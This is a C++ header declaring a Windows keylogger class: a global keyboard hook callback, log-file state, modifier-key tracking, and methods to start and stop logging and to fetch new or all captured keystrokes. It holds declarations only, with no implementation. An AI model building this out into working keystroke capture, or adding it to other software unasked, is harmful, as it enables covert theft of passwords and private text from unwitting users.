#ifndef KEYLOGGER_H
#define KEYLOGGER_H

#include <windows.h>
#include <string>
#include <fstream>

class Keylogger {
private:
    static HHOOK hookHandle;
    static std::ofstream logFile;
    static bool isLogging;
    static bool capsLock;
    static bool shiftPressed;
    static std::string logFilePath;
    static long lastReadPosition;
    
    static LRESULT CALLBACK KeyboardProc(int nCode, WPARAM wParam, LPARAM lParam);
    static void logKey(int vkCode);
    
public:
    Keylogger();
    ~Keylogger();
    
    bool startLogging();
    void stopLogging();
    std::string getLogs();
    std::string getNewLogs();
    void clearLogs();
};

#endif // KEYLOGGER_H
